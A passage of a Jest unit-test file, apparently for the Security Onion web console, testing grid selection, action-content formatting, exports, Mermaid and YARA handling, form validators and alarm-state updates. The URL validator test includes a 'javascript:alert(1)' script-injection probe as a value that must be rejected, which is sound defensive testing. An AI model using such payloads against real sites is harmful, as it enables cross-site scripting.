    { alarmId: 'local-1', status: 'alarm', gridId: '' },
    { alarmId: 'sub-2', status: 'ok', gridId: 'subgrid1' },
  ]);
  expect(app.isAlarmActive('subgrid1')).toBe(false);
  expect(app.isAlarmActive('')).toBe(true);
});

test('getSelectedGrid', () => {
  app.subgrids = [{id: 'g1', name: 'Grid 1'}, {id: 'g2', name: 'Grid 2'}];
  app.selectedGridId = 'g1';
  expect(app.getSelectedGrid()).toStrictEqual({id: 'g1', name: 'Grid 1'});

  app.selectedGridId = 'g2';
  expect(app.getSelectedGrid()).toStrictEqual({id: 'g2', name: 'Grid 2'});

  app.selectedGridId = 'g3';
  expect(app.getSelectedGrid()).toBe(undefined);
});

test('onGridSelected updates route and reloads notifications when licensed', () => {
  app.$route = { path: '/alerts', query: {} };
  app.$router = { push: jest.fn() };
  app.isLicensed = jest.fn(() => true);
  app.FEAT_NTF = 'ntf';
  app.notificationsStarted = true;
  app.notifications = [{ id: 'main-1' }];
  app.notificationsTruncated = true;
  app.unreadCount = 3;
  app.selectedGridId = 'subgrid-1';
  app.loadUnreadCount = jest.fn();
  app.loadNotifications = jest.fn();
  app.notificationMenu = true;

  app.onGridSelected();

  expect(app.$router.push).toHaveBeenCalledWith({ path: '/alerts', query: { gridId: 'subgrid-1' } });
  expect(app.notifications).toEqual([]);
  expect(app.notificationsTruncated).toBe(false);
  expect(app.unreadCount).toBe(0);
  expect(app.lastLoadedNotificationGridId).toBe('subgrid-1');
  expect(app.loadUnreadCount).toHaveBeenCalled();
  expect(app.loadNotifications).toHaveBeenCalled();
});

describe('formatActionContent', () => {
  const app = global.getApp();
  const mockEvent = {
    soc_id: 'event123',
    'source.ip': '192.168.1.100',
    'destination.port': 80,
  };

  beforeEach(() => {
    // Reset selectedGridId before each test if necessary
    app.selectedGridId = 'localGrid';
  });

  test('should return null if content is null or undefined', () => {
    expect(app.formatActionContent(null, mockEvent, 'someField', 'someValue')).toBeNull();
    expect(app.formatActionContent(undefined, mockEvent, 'someField', 'someValue')).toBeNull();
  });

  test('should replace standard placeholders', () => {
    const content = 'Event: {eventId}, Field: {field}, Value: {value}, OtherValue: {value}, Grid: {gridId}';
    const expected = 'Event: event123, Field: srcIP, Value: 1.2.3.4, OtherValue: 1.2.3.4, Grid: localGrid';
    expect(app.formatActionContent(content, mockEvent, 'srcIP', '1.2.3.4')).toBe(expected);
  });

  test('should replace eventJson placeholder', () => {
    const content = 'Event JSON: {eventJson}';
    const expected = `Event JSON: ${JSON.stringify(mockEvent)}`;
    expect(app.formatActionContent(content, mockEvent, 'someField', 'someValue')).toBe(expected);
  });

  test('should replace dynamic field placeholders', () => {
    const content = 'Source IP: {:source.ip}, Dest Port: {:destination.port}';
    const expected = 'Source IP: 192.168.1.100, Dest Port: 80';
    expect(app.formatActionContent(content, mockEvent, 'someField', 'someValue')).toBe(expected);
  });

  test('should handle URI encoding correctly (uriEncode=true by default)', () => {
    const content = 'Value: {value}, Dynamic: {:source.ip}';
    const mockEventWithSpace = { soc_id: 'event123', 'source.ip': '10.0.0.1 10.0.0.2' };
    const expected = 'Value: space%20value, Dynamic: 10.0.0.1%2010.0.0.2';
    expect(app.formatActionContent(content, mockEventWithSpace, 'field', 'space value')).toBe(expected);
  });

  test('should handle URI encoding correctly (uriEncode=false)', () => {
    const content = 'Value: {value}, Dynamic: {:source.ip}';
    const mockEventWithSpace = { soc_id: 'event123', 'source.ip': '10.0.0.1 10.0.0.2' };
    const expected = 'Value: space value, Dynamic: 10.0.0.1 10.0.0.2';
    expect(app.formatActionContent(content, mockEventWithSpace, 'field', 'space value', false)).toBe(expected);
  });

  test('should handle missing dynamic fields gracefully', () => {
    const content = 'Source IP: {:source.ip}, Missing Field: {:non.existent.field}';
    const expected = 'Source IP: 192.168.1.100, Missing Field: {:non.existent.field}';
    expect(app.formatActionContent(content, mockEvent, 'someField', 'someValue')).toBe(expected);
  });

  test('should handle content with no placeholders', () => {
    const content = 'This is a static string.';
    expect(app.formatActionContent(content, mockEvent, 'someField', 'someValue')).toBe(content);
  });

  test('should handle various data types for values', () => {
    const content = 'Value: {value}, Dynamic Num: {:destination.port}';
    const expected = 'Value: 12345, Dynamic Num: 80';
    expect(app.formatActionContent(content, mockEvent, 'field', 12345)).toBe(expected);

    const expectedBool = 'Value: true, Dynamic Num: 80';
    expect(app.formatActionContent(content, mockEvent, 'field', true)).toBe(expectedBool);
  });

  test('should use selectedGridId from app instance', () => {
    app.selectedGridId = 'customGrid123';
    const content = 'Grid: {gridId}';
    const expected = 'Grid: customGrid123';
    expect(app.formatActionContent(content, mockEvent, 'field', 'value')).toBe(expected);
  });
});

test('apiRequestCallback', () => {
  req = {};
  app.selectedGridId = '';

  // Default case
  var newReq = app.apiRequestCallback(req);
  expect(newReq.params).toBe(undefined);

  // Local grid specified in request
  req.params = { gridId: '' };
  var newReq = app.apiRequestCallback(req);
  expect(newReq.params).toStrictEqual({});

  // Remote grid specified in request
  req.params = { gridId: 'abc' };
  var newReq = app.apiRequestCallback(req);
  expect(newReq.params).toStrictEqual({ gridId: 'abc' });

  // Remote grid specified in selectedGridId
  req = {}
  app.selectedGridId = 'xyz';
  var newReq = app.apiRequestCallback(req);
  expect(newReq.params).toStrictEqual({ gridId: 'xyz' });
});

test('dateToRangeQuery', () => {
  app.i18n.timePickerFormat = 'YYYY/MM/DD hh:mm:ss A';
  const tests = [
    {
      input: 0,
      output: '1969/12/31 11:59:59 PM - 1970/01/01 12:00:01 AM',
    },
    {
      input: new Date(0),
      output: '1969/12/31 11:59:59 PM - 1970/01/01 12:00:01 AM',
    },
    {
      input: '2025-05-29T16:26:04.226Z',
      output: '2025/05/29 04:26:03 PM - 2025/05/29 04:26:05 PM',
    },
    {
      input: new Date('2025-05-29T16:26:04.226Z'),
      output: '2025/05/29 04:26:03 PM - 2025/05/29 04:26:05 PM',
    },
    {
      input: 'x',
      output: 'Invalid date - Invalid date'
    },
    {
      input: null,
      output: 'Invalid date - Invalid date',
    },
  ];

  const orig = console.warn;
  console.warn = jest.fn();

  for (let t of tests) {
    const out = app.dateToRangeQuery(t.input, 'UTC').t;
    expect(out).toBe(t.output);
  }

  expect(console.warn).toHaveBeenCalledTimes(1);
  console.warn = orig;
});

describe('export', () => {
  const app = global.getApp();
  let mockShowTip;
  let mockShowError;
  let mockStartLoading;
  let mockStopLoading;

  beforeEach(() => {
    resetPapi();
    mockShowTip = jest.fn();
    mockShowError = jest.fn();
    mockStartLoading = jest.fn();
    mockStopLoading = jest.fn();

    app.showTip = mockShowTip;
    app.showError = mockShowError;
    app.startLoading = mockStartLoading;
    app.stopLoading = mockStopLoading;
    app.i18n = { exportJobEnqueued: 'Export job enqueued.' };
    app.exportNodeId = 'testNodeId';
  });

  test('should successfully enqueue an export job', async () => {
    const mockParams = { query: 'test' };
    const mockResponse = { data: { jobId: '123' } };
    const papiPostMock = mockPapi('post', mockResponse);

    await app.export(mockParams);

    expect(mockStartLoading).toHaveBeenCalledTimes(1);
    expect(papiPostMock).toHaveBeenCalledWith('job/', {
      kind: 'reports',
      nodeId: 'testNodeId',
      filter: {
        parameters: mockParams
      }
    });
    expect(mockShowTip).toHaveBeenCalledWith('Export job enqueued.');
    expect(mockShowError).not.toHaveBeenCalled();
    expect(mockStopLoading).toHaveBeenCalledTimes(1);
  });

  test('should handle export job failure', async () => {
    const mockParams = { query: 'test' };
    const mockError = new Error('Export failed');
    const papiPostMock = mockPapi('post', Promise.reject(mockError));

    await app.export(mockParams);

    expect(mockStartLoading).toHaveBeenCalledTimes(1);
    expect(papiPostMock).toHaveBeenCalledWith('job/', {
      kind: 'reports',
      nodeId: 'testNodeId',
      filter: {
        parameters: mockParams
      }
    });
    expect(mockShowTip).not.toHaveBeenCalled();
    expect(mockShowError).toHaveBeenCalledWith(mockError);
    expect(mockStopLoading).toHaveBeenCalledTimes(1);
  });

  test('should handle empty response data gracefully', async () => {
    const mockParams = { query: 'test' };
    const mockResponse = { data: null };
    const papiPostMock = mockPapi('post', mockResponse);

    await app.export(mockParams);

    expect(mockStartLoading).toHaveBeenCalledTimes(1);
    expect(papiPostMock).toHaveBeenCalledWith('job/', {
      kind: 'reports',
      nodeId: 'testNodeId',
      filter: {
        parameters: mockParams
      }
    });
    expect(mockShowTip).not.toHaveBeenCalled(); // showTip should not be called if response.data is null
    expect(mockShowError).not.toHaveBeenCalled();
    expect(mockStopLoading).toHaveBeenCalledTimes(1);
  });

  test('should enqueue an export job with date params', async () => {
    const mockParams = { query: 'test' };
    const beginDate = '2025-07-01T00:00:00Z';
    const endDate = '2025-07-24T23:59:59Z';
    const mockResponse = { data: { jobId: '456' } };
    const papiPostMock = mockPapi('post', mockResponse);

    await app.export(mockParams, beginDate, endDate);

    expect(mockStartLoading).toHaveBeenCalledTimes(1);
    expect(papiPostMock).toHaveBeenCalledWith('job/', {
      kind: 'reports',
      nodeId: 'testNodeId',
      filter: {
        beginTime: beginDate,
        endTime: endDate,
        parameters: mockParams
      }
    });
    expect(mockShowTip).toHaveBeenCalledWith('Export job enqueued.');
    expect(mockShowError).not.toHaveBeenCalled();
    expect(mockStopLoading).toHaveBeenCalledTimes(1);
  });

  test('should handle export job failure with date params', async () => {
    const mockParams = { query: 'test' };
    const beginDate = '2025-07-01T00:00:00Z';
    const endDate = '2025-07-24T23:59:59Z';
    const mockError = new Error('Export failed');
    const papiPostMock = mockPapi('post', Promise.reject(mockError));

    await app.export(mockParams, beginDate, endDate);

    expect(mockStartLoading).toHaveBeenCalledTimes(1);
    expect(papiPostMock).toHaveBeenCalledWith('job/', {
      kind: 'reports',
      nodeId: 'testNodeId',
      filter: {
        beginTime: beginDate,
        endTime: endDate,
        parameters: mockParams
      }
    });
    expect(mockShowTip).not.toHaveBeenCalled();
    expect(mockShowError).toHaveBeenCalledWith(mockError);
    expect(mockStopLoading).toHaveBeenCalledTimes(1);
  });

  test('should use tip if canceled error', () => {
    const oldShowError = app.showError;
    const oldShowTip = app.showTip;
    app.showError = origShowError;
    try {
      const mockShowTip = jest.fn();
      app.showTip = mockShowTip;
      err = new Object();
      err.name = "CanceledError";
      app.showError(err);
      expect(mockShowTip).toHaveBeenCalledWith(app.i18n.requestCanceled);
    } finally {
      app.showTip = oldShowTip;
      app.showError = oldShowError;
    } 
  });
});

test('performMermaidRegexes', () => {
  expect(app.performMermaidRegexes('regular text')).toBe('regular text');
  expect(app.performMermaidRegexes('')).toBe('');

  const mermaidWithBothIssues = `
\`\`\`mermaid
graph TD
    A[Start: Begin]

    B[Step: Process]
    A --> B
\`\`\``;

  const expectedBothFixed = `
\`\`\`mermaid
graph TD
    A[Start∶ Begin]
    B[Step∶ Process]
    A --> B
\`\`\``;

  expect(app.performMermaidRegexes(mermaidWithBothIssues)).toBe(expectedBothFixed);

  expect(app.performMermaidRegexes('a: b\n\n```mermaid\nA: B\n\nC\n```\nc: d\n\n```mermaid\nE:F\n```'))
    .toBe('a: b\n\n```mermaid\nA∶ B\nC\n```\nc: d\n\n```mermaid\nE∶F\n```');
  expect(app.performMermaidRegexes('```mermaid\nA: B\n\nC')).toBe('```mermaid\nA: B\n\nC');
  expect(app.performMermaidRegexes('```js\na: b\n\nc\n```')).toBe('```js\na: b\n\nc\n```');

  const long = 'key: value\n\n'.repeat(20000);
  expect(app.performMermaidRegexes(long)).toBe(long);
});

test('formatMarkdownMermaid', () => {
  const formatMarkdown = jest.spyOn(app, 'formatMarkdown').mockImplementation(text => '<p>' + text + '</p>');
  const renderMermaid = jest.spyOn(app, 'renderMermaid').mockImplementation(() => {});

  expect(app.formatMarkdownMermaid('```mermaid\nA[Start: Begin]\n```')).toBe('<p>```mermaid\nA[Start∶ Begin]\n```</p>');
  expect(formatMarkdown).toHaveBeenCalledWith('```mermaid\nA[Start∶ Begin]\n```', true, false);
  expect(renderMermaid).toHaveBeenCalledTimes(1);

  app.formatMarkdownMermaid('streaming', false);
  expect(renderMermaid).toHaveBeenCalledTimes(1);

  app.formatMarkdownMermaid('```mermaid\nAlice->>Bob: Hello\n```', true, true);
  expect(formatMarkdown).toHaveBeenLastCalledWith('```mermaid\nAlice->>Bob: Hello\n```', true, true);

  expect(app.formatMarkdownMermaid('')).toBe('');
  expect(app.formatMarkdownMermaid(null)).toBe('');

  formatMarkdown.mockRestore();
  renderMermaid.mockRestore();
});

test('verifyRuleSyntax - implementation', () => {
  const _old = app.ruleValidators;
	app.ruleValidators = {
		engine: [
			{ pattern: /1/m, message: 'should not have 1', match: true },
			{ pattern: /2/m, message: 'should have 2', match: false },
			{ pattern: /3/m, message: 'should not have 3', match: true },
		],
	};

	let detect = {
		content: '1',
		language: 'engine',
	};
	let msg = app.verifyRuleSyntax(detect);
	expect(msg).toBe('should not have 1');

	detect.content = '2';
	msg = app.verifyRuleSyntax(detect);
	expect(msg).toBe(null);

	detect.content = '3';
	msg = app.verifyRuleSyntax(detect);
	expect(msg).toBe('should have 2');

	detect.content = '23';
	msg = app.verifyRuleSyntax(detect);
	expect(msg).toBe('should not have 3');

	detect.content = '123';
	msg = app.verifyRuleSyntax(detect);
	expect(msg).toBe('should not have 1');

	detect.content = '321';
	msg = app.verifyRuleSyntax(detect);
	expect(msg).toBe('should not have 1');

	detect.content = '24';
	msg = app.verifyRuleSyntax(detect);
	expect(msg).toBe(null);

  app.ruleValidators = _old;
});

test('yaraContentForSyntaxCheck skips securityonion-yara preambles', () => {
  expect(app.yaraContentForSyntaxCheck('rule X { condition: true }')).toBe('rule X { condition: true }');
  expect(app.yaraContentForSyntaxCheck('\n\n  rule X { condition: true }').startsWith('rule X')).toBe(true);
  expect(app.yaraContentForSyntaxCheck('import "pe"\nrule X { condition: true }').startsWith('rule X')).toBe(true);
  expect(app.yaraContentForSyntaxCheck('import "pe" /* c */\r\nimport "math" // c\r\nrule X { condition: true }')).toBe('rule X { condition: true }');
  expect(app.yaraContentForSyntaxCheck('import "pe"\r\nrule X { condition: true }')).toBe('rule X { condition: true }');
  expect(app.yaraContentForSyntaxCheck('import "pe"\r\n\r\nprivate  rule X { condition: true }')).toBe('rule X { condition: true }');
  expect(app.yaraContentForSyntaxCheck('/* rule NotTheRule */\nrule X { condition: true }')).toBe('rule X { condition: true }');
  expect(app.yaraContentForSyntaxCheck('// c\nrule X { condition: true }').startsWith('rule X')).toBe(true);
  expect(app.yaraContentForSyntaxCheck('/* Rule Set */\nrule X { condition: true }').startsWith('rule X')).toBe(true);
  expect(app.yaraContentForSyntaxCheck('private rule X { condition: true }').startsWith('rule X')).toBe(true);
  expect(app.yaraContentForSyntaxCheck('private\trule X { condition: true }').startsWith('private')).toBe(true);
  expect(app.yaraContentForSyntaxCheck('global rule X { condition: true }').startsWith('global')).toBe(true);
  expect(app.yaraContentForSyntaxCheck('include "x.yar"\nrule X { condition: true }').startsWith('include')).toBe(true);
  expect(app.yaraContentForSyntaxCheck('import \'pe\'\nrule X { condition: true }').startsWith('import')).toBe(true);
  expect(app.yaraContentForSyntaxCheck('import "pe"rule X { condition: true }').startsWith('import')).toBe(true);
  expect(app.yaraContentForSyntaxCheck('/* no end')).toBe('');
  expect(app.yaraContentForSyntaxCheck('')).toBe('');
});

test('validator: required', () => {
  const v = app.validators.required;
  expect(v('')).toBe(_i18n.required);
  expect(v(null)).toBe(_i18n.required);
  expect(v(undefined)).toBe(_i18n.required);
  expect(v(0)).toBe(_i18n.required);
  expect(v(false)).toBe(_i18n.required);
  expect(v('a')).toBe(true);
  expect(v('hello')).toBe(true);
  expect(v(1)).toBe(true);
});

test('validator: email', () => {
  const v = app.validators.email;
  expect(v('')).toBe(true);
  expect(v(null)).toBe(true);
  expect(v(undefined)).toBe(true);
  expect(v('x@x.x')).toBe(true);
  expect(v('user@example.com')).toBe(true);
  expect(v('Something <x@x.x>')).toBe(true);
  expect(v('Security Onion <alerts@example.com>')).toBe(true);
  expect(v('"Security Onion" <alerts@example.com>')).toBe(true);
  expect(v('  x@x.x  ')).toBe(true);
  expect(v('invalid')).toBe(_i18n.invalidEmail);
  expect(v('no-at-sign.com')).toBe(_i18n.invalidEmail);
  expect(v('user@domain')).toBe(_i18n.invalidEmail);
  expect(v('@domain.com')).toBe(_i18n.invalidEmail);
  expect(v('user@domain.')).toBe(_i18n.invalidEmail);
  expect(v('Something user@example.com')).toBe(_i18n.invalidEmail);
  expect(v('Something <user@domain>')).toBe(_i18n.invalidEmail);
});

test('validator: url', () => {
  const v = app.validators.url;
  expect(v('')).toBe(true);
  expect(v(null)).toBe(true);
  expect(v(undefined)).toBe(true);
  expect(v('https://hooks.slack.com/services/xxx')).toBe(true);
  expect(v('http://localhost:8080/hook')).toBe(true);
  expect(v('https://matrix.example.com/_matrix/hookshot/123')).toBe(true);
  expect(v('http://192.168.1.100/webhook')).toBe(true);
  expect(v('ftp://example.com')).toBe(_i18n.invalidUrl);
  expect(v('not-a-url')).toBe(_i18n.invalidUrl);
  expect(v('http://')).toBe(_i18n.invalidUrl);
  expect(v('https://')).toBe(_i18n.invalidUrl);
  expect(v('javascript:alert(1)')).toBe(_i18n.invalidUrl);
});

test('validator: number', () => {
  const v = app.validators.number;
  expect(v('a')).toBe(_i18n.required);
  expect(v('1.1')).toBe(_i18n.required);
  expect(v(1.1)).toBe(_i18n.required);
  expect(v('1')).toBe(true);
  expect(v(1)).toBe(true);
  expect(v(1.0)).toBe(true);
  expect(v('1.0')).toBe(true);
  expect(v('0')).toBe(true);
});

test('validator: hours', () => {
  const v = app.validators.hours;
  expect(v('a')).toBe(_i18n.invalidHours);
  expect(v('11111')).toBe(_i18n.invalidHours);
  expect(v('0.11111')).toBe(_i18n.invalidHours);
  expect(v('1.1.1')).toBe(_i18n.invalidHours);
  expect(v('')).toBe(true);
  expect(v(null)).toBe(true);
  expect(v('1')).toBe(true);
  expect(v('1111.1111')).toBe(true);
});

test('validator: shortLengthLimit', () => {
  const v = app.validators.shortLengthLimit;
  expect(v('a')).toBe(true);
  expect(v('a'.repeat(99))).toBe(true);
  expect(v('a'.repeat(100))).toBe(_i18n.required);
  expect(v('a'.repeat(200))).toBe(_i18n.required);
});

test('validator: longLengthLimit', () => {
  const v = app.validators.longLengthLimit;
  expect(v('a')).toBe(true);
  expect(v('a'.repeat(1000))).toBe(true);
});

test('validator: noteLengthLimit', () => {
  const v = app.validators.noteLengthLimit;
  expect(v('a')).toBe(true);
  expect(v('a'.repeat(150))).toBe(true);
  expect(v('a'.repeat(151))).toBe(_i18n.ruleMaxLen);
});

test('validator: fileNotEmpty', () => {
  const v = app.validators.fileNotEmpty;
  expect(v(null)).toBe(true);
  expect(v({ size: 100 })).toBe(true);
  expect(v({ size: 0 })).toBe(_i18n.fileEmpty);
});

test('validator: fileRequired', () => {
  const v = app.validators.fileRequired;
  expect(v(null)).toBe(_i18n.required);
  expect(v({ length: 0 })).toBe(_i18n.required);
  expect(v({ length: 1 })).toBe(true);
  expect(v('file.txt')).toBe(true);
});

test('validator: cidrFormat', () => {
  const v = app.validators.cidrFormat;
  expect(v('')).toBe(true);
  expect(v(null)).toBe(true);
  expect(v('$HOME_NET')).toBe(true);
  expect(v('$Home_Net')).toBe(true);
  expect(v('!$DNS')).toBe(true);
  expect(v('!$_')).toBe(true);
  expect(v('0.0.0.0/16')).toBe(true);
  expect(v('192.168.1.0/24')).toBe(true);
  expect(v('0::0/32')).toBe(true);
  expect(v('2001:DB88:3333:4444:CCCC:DDDD:EEEE:FFFF/64')).toBe(true);
  expect(v('2001:db88:3333:4444:cccc:dddd:eeee:ffff/64')).toBe(true);
  expect(v('x')).toBe(_i18n.invalidCidrOrVar);
  expect(v('#')).toBe(_i18n.invalidCidrOrVar);
  expect(v('!#')).toBe(_i18n.invalidCidrOrVar);
  expect(v('#1')).toBe(_i18n.invalidCidrOrVar);
  expect(v('!#1')).toBe(_i18n.invalidCidrOrVar);
  expect(v('_')).toBe(_i18n.invalidCidrOrVar);
  expect(v('1.2.3.4')).toBe(_i18n.invalidCidrOrVar);
  expect(v('0::0')).toBe(_i18n.invalidCidrOrVar);
  expect(v('256.256.256.256/32')).toBe(_i18n.invalidCidrOrVar);
  expect(v('0::0::0/16')).toBe(_i18n.invalidCidrOrVar);
  expect(v('google.com')).toBe(_i18n.invalidCidrOrVar);
});

test('validator: lowercase', () => {
  const v = app.validators.lowercase;
  expect(v('')).toBe(true);
  expect(v(null)).toBe(true);
  expect(v('abc')).toBe(true);
  expect(v('ABC')).toBe(_i18n.lowercaseRequired);
  expect(v('Abc')).toBe(_i18n.lowercaseRequired);
});

test('validator: minPassLen', () => {
  const v = app.validators.minPassLen;
  expect(v('')).toBe(true);
  expect(v(null)).toBe(true);
  expect(v('a'.repeat(7))).toBe(_i18n.ruleMinLen);
  expect(v('a'.repeat(8))).toBe(true);
  expect(v('a'.repeat(20))).toBe(true);
});

test('validator: maxPassLen', () => {
  const v = app.validators.maxPassLen;
  expect(v('')).toBe(true);
  expect(v(null)).toBe(true);
  expect(v('a'.repeat(72))).toBe(true);
  expect(v('a'.repeat(73))).toBe(_i18n.ruleMaxLen);
});

test('validator: badPassChars', () => {
  const v = app.validators.badPassChars;
  expect(v('')).toBe(true);
  expect(v(null)).toBe(true);
  expect(v('abc123')).toBe(true);
  expect(v('pass"word')).toBe(_i18n.rulePassBadChars);
  expect(v("pass'word")).toBe(_i18n.rulePassBadChars);
  expect(v('pass$word')).toBe(_i18n.rulePassBadChars);
  expect(v('pass&word')).toBe(_i18n.rulePassBadChars);
  expect(v('pass!word')).toBe(_i18n.rulePassBadChars);
});

test('validator: minLength factory', () => {
  const v5 = app.validators.minLength(5);
  expect(v5('')).toBe(_i18n.ruleMinLen);
  expect(v5(null)).toBe(_i18n.ruleMinLen);
  expect(v5('abcd')).toBe(_i18n.ruleMinLen);
  expect(v5('abcde')).toBe(true);
  expect(v5('abcdef')).toBe(true);
});

test('validator: maxLength factory', () => {
  const v5 = app.validators.maxLength(5);
  expect(v5('')).toBe(true);
  expect(v5(null)).toBe(true);
  expect(v5('abcd')).toBe(true);
  expect(v5('abcde')).toBe(_i18n.ruleMaxLen);
  expect(v5('abcdef')).toBe(_i18n.ruleMaxLen);
});

test('validator: minValue factory', () => {
  const v0 = app.validators.minValue(0);
  const message = _i18n.ruleMinValue.replace('{limit}', 0);
  expect(v0(0)).toBe(true);
  expect(v0(0.5)).toBe(true);
  expect(v0('3')).toBe(true);
  expect(v0(-1)).toBe(message);
  expect(v0('')).toBe(message);
  expect(v0(null)).toBe(message);
  expect(v0('abc')).toBe(message);
});

test('validator: maxValue factory', () => {
  const v1 = app.validators.maxValue(1);
  const message = _i18n.ruleMaxValue.replace('{limit}', 1);
  expect(v1(1)).toBe(true);
  expect(v1(0.25)).toBe(true);
  expect(v1(1.5)).toBe(message);
  expect(v1('')).toBe(message);
  expect(v1(null)).toBe(message);
  expect(v1('abc')).toBe(message);
});

test('validator: fileSizeLimit factory', () => {
  const formatFn = (n) => n + ' bytes';
  const v = app.validators.fileSizeLimit(1000, formatFn);
  expect(v(null)).toBe(true);
  expect(v({ size: 500 })).toBe(true);
  expect(v({ size: 999 })).toBe(true);
  expect(v({ size: 1000 })).toBe(_i18n.fileTooLarge.replace('{maxUploadSizeBytes}', '1000 bytes'));
  expect(v({ size: 2000 })).toBe(_i18n.fileTooLarge.replace('{maxUploadSizeBytes}', '1000 bytes'));
});

test('validator: matches factory', () => {
  const v = app.validators.matches('secret');
  expect(v('')).toBe(_i18n.passwordMustMatch);
  expect(v(null)).toBe(_i18n.passwordMustMatch);
  expect(v('wrong')).toBe(_i18n.passwordMustMatch);
  expect(v('secret')).toBe(true);
});

test('updateAgenticParams replaces the cached assistant params with the pushed block', () => {
  app.parameters = { assistant: { enabled: true, availableAgents: [{ name: 'Old' }] }, docsUrl: 'keep' };

  app.updateAgenticParams({
    enabled: true,
    availableAgents: [{ name: 'New' }],
    availableSkills: [{ name: 'hunt' }],
    somethingAddedLater: 42,
  });

  const assistant = app.parameters.assistant;
  expect(assistant.availableAgents).toEqual([{ name: 'New' }]);
  expect(assistant.availableSkills).toEqual([{ name: 'hunt' }]);
  expect(assistant.somethingAddedLater).toBe(42);
  // Only the assistant block is replaced.
  expect(app.parameters.docsUrl).toBe('keep');
});

test('updateAgenticParams ignores a push that arrives before parameters load', () => {
  app.parameters = null;
  expect(() => app.updateAgenticParams({ availableAgents: [] })).not.toThrow();

  app.parameters = { assistant: { availableAgents: [{ name: 'Old' }] } };
  app.updateAgenticParams(null);
  expect(app.parameters.assistant.availableAgents).toEqual([{ name: 'Old' }]);
});

test('a server settings reload republishes the assistant params so open pages re-derive', () => {
  const handler = jest.fn();
  app.socket = {};
  app.subscriptions = [];
  app.subscribe('assistant:agentic', handler);
  app.parameters = { assistant: { availableAgents: [{ name: 'Triage' }] } };

  // What loadServerSettings does once it has refreshed the parameters.
  app.publish('assistant:agentic', app.parameters.assistant);

  expect(handler).toHaveBeenCalledWith(app.parameters.assistant);
});

const stubServerSettings = (assistant) => {
  app.subgrids = [];
  app.gridInfo = {};
  app.parameterCallback = null;
  app.loadServerSettingsTime = 0;
  global.document.getElementById = jest.fn().mockReturnValue(true);
  resetPapi();
  app.papi.get = jest.fn().mockResolvedValue({ data: { parameters: { assistant: assistant }, userId: 'myUserId' } });
};

test('a server settings reload only republishes assistant params that actually changed', async () => {
  const handler = jest.fn();
  app.socket = {};
  app.subscriptions = [];
  app.subscribe('assistant:agentic', handler);
  app.lastAgenticParamsJson = null;

  const agents = [{ name: 'Triage' }];
  stubServerSettings({ enabled: true, availableAgents: agents });
  await app.loadServerSettings();
  expect(handler).toHaveBeenCalledTimes(1);

  stubServerSettings({ enabled: true, availableAgents: agents });
  await app.loadServerSettings();
  expect(handler).toHaveBeenCalledTimes(1);

  stubServerSettings({ enabled: true, availableAgents: [{ name: 'Triage' }, { name: 'Hunter' }] });
  await app.loadServerSettings();
  expect(handler).toHaveBeenCalledTimes(2);
});

test('a live agentic push is not republished again by the next settings reload', async () => {
  const handler = jest.fn();
  app.socket = {};
  app.subscriptions = [];
  app.subscribe('assistant:agentic', handler);
  app.parameters = { assistant: { availableAgents: [{ name: 'Old' }] } };
  app.lastAgenticParamsJson = null;

  const pushed = { enabled: true, availableAgents: [{ name: 'Triage' }] };
  app.updateAgenticParams(pushed);

  stubServerSettings(pushed);
  await app.loadServerSettings();

  expect(handler).not.toHaveBeenCalled();
});

test('parseMultiDocYaml', () => {
  expect(app.parseMultiDocYaml('---\nid: a\nlevel: 3\n---\n---\nname: b\n')).toEqual([{ id: 'a', level: '3' }, { name: 'b' }]);
  expect(app.parseMultiDocYaml('')).toEqual([]);
  expect(app.parseMultiDocYaml('id: a\n---\n')).toEqual([{ id: 'a' }]);
});

test('loadAlarmStates populates alarmStates and marks alarmStatesLoaded even without notification license', async () => {
  app.username = 'test@example.com';
  app.isLicensed = jest.fn(() => false);
  app.alarmStates = [];
  app.alarmStatesLoaded = false;

  resetPapi();
  const mockStates = [{ alarmId: 'alarm-1', nodeId: 'node-1', status: 'alarm' }];
  app.papi.get = jest.fn().mockResolvedValue({ data: mockStates });

  await app.loadAlarmStates();

  expect(app.papi.get).toHaveBeenCalledWith('alarms/states', { params: { gridId: '' } });
  expect(app.alarmStates).toEqual([{ alarmId: 'alarm-1', nodeId: 'node-1', status: 'alarm', gridId: '' }]);
  expect(app.alarmStatesLoaded).toBe(true);
});

test('loadServerSettings fetches alarm states on initial load and skips subsequent loads when already loaded', async () => {
  app.username = 'test@example.com';
  app.alarmStatesLoaded = false;
  const originalLoadAlarmStates = app.loadAlarmStates;
  app.loadAlarmStates = jest.fn().mockImplementation(() => {
    app.alarmStatesLoaded = true;
    return Promise.resolve();
  });

  const fakeInfo = {
    userId: 'user-1',
    notificationsStarted: false,
    parameters: {},
  };

  stubServerSettings({});
  app.papi.get = jest.fn().mockResolvedValue({ data: fakeInfo });

  // First call: alarm states not yet loaded
  await app.loadServerSettings();
  expect(app.loadAlarmStates).toHaveBeenCalledTimes(1);

  // Second call: alarm states already loaded, should NOT fetch again
  app.loadServerSettingsTime = 0;
  await app.loadServerSettings();
  expect(app.loadAlarmStates).toHaveBeenCalledTimes(1);

  app.loadAlarmStates = originalLoadAlarmStates;
});

test('openWebsocket onopen reloads alarm states to reconcile state on reconnect', () => {
  app.loadAlarmStates = jest.fn();
  app.updateStatus = jest.fn();
  app.wsUrl = 'ws://localhost/ws';
  app.socket = null;

  global.WebSocket = jest.fn().mockImplementation(() => {
    return {
      readyState: 0,
      onopen: null,
      onclose: null,
      onmessage: null,
      onerror: null,
    };
  });

  app.openWebsocket();
  expect(app.socket).not.toBeNull();
  expect(typeof app.socket.onopen).toBe('function');

  app.socket.onopen({});

  expect(app.loadAlarmStates).toHaveBeenCalled();
  expect(app.connected).toBe(true);
});

test('onAlarmDelete removes matching alarm states and updates UI indicators', () => {
  app.updateStatus = jest.fn();
  app.setFavicon = jest.fn();
  app.updateTitle = jest.fn();

  app.alarmStates = [
    { alarmId: 'alarm-1', nodeId: 'node-1', status: 'alarm' },
    { alarmId: 'alarm-2', nodeId: 'node-2', status: 'alarm' },
  ];

  expect(app.isAlarmActive()).toBe(true);

  // Delete alarm-1 via object payload
  app.onAlarmDelete({ alarmId: 'alarm-1' });

  expect(app.alarmStates).toEqual([
    { alarmId: 'alarm-2', nodeId: 'node-2', status: 'alarm' },
  ]);
  expect(app.updateStatus).toHaveBeenCalledTimes(1);
  expect(app.setFavicon).toHaveBeenCalledTimes(1);
  expect(app.updateTitle).toHaveBeenCalledTimes(1);
  expect(app.isAlarmActive()).toBe(true);

  // Delete alarm-2 via string payload
  app.onAlarmDelete('alarm-2');

  expect(app.alarmStates).toEqual([]);
  expect(app.updateStatus).toHaveBeenCalledTimes(2);
